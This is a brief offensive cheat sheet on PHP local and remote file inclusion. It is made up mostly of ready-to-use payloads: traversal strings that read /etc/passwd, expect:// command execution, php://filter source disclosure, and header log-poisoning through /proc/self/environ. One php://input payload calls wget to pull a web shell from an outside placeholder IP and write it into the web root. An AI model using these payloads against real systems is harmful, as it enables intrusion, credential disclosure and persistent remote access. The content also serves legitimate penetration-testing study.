# File Inclusion

## Local File Inclusion

```
http://blah.com/home.php?resource=resetpassword
http://blah.com/home.php?resource=/etc/passwd
http://blah.com/home.php?resource=../../etc/passwd
```



- Include files into the page that exist on the vulnerable server
- Look for parameters that take filenames
- May have to use a directory traversal attack
- Try different encodings
  - URL
  - Double URL
  - UTF
  - Unicode
- Adding extra . and / to avoid filters
- May have to use a null byte for file extension validation

## Remote File Inclusion

- Similar to local
- Include a resource from a remote server

```
http://blah.com/home.php?resource=http://xxx.xxx.xxx.xxx\exploit\pwn.php 
```

## Get a shell

- Path Traversal to files that disclose login credentials

### PHP Wrappers 

- PHP Expect

  - Allows execution of system commands
  - Not enabled by default

  ```
  test.php?page=expect://ls
  ```

  

- PHP://input
  - Payload is sent in a POST request 

```
test.php?page=php://input

<? system('wget http://xxx.xxx.xxx.xxx/shell.php -O /var/www/shell.php');?>
```

- PHP://filter
  - Output is encoded in base64

```
test.php?page=php://filter/convert.base64-encode/resource=../../../../../etc/passwd
```

### Proc

- Can result in code execution via the User Agent

```
test.php?page=../../../../proc/self/environ
User-Agent: <?=phpinfo(); ?>
```

- Can result in code execution via the Referer header
  - Would need to know the directory structure of the proc/self/fd directory to find the proc file that contains the error log 

```
test.php?page=../../../proc/self/fd/{filedescriptor}
Referer: <?=phpinfo();?>
```

### Resources

<https://highon.coffee/blog/lfi-cheat-sheet/>

<https://l.avala.mp/?p=241>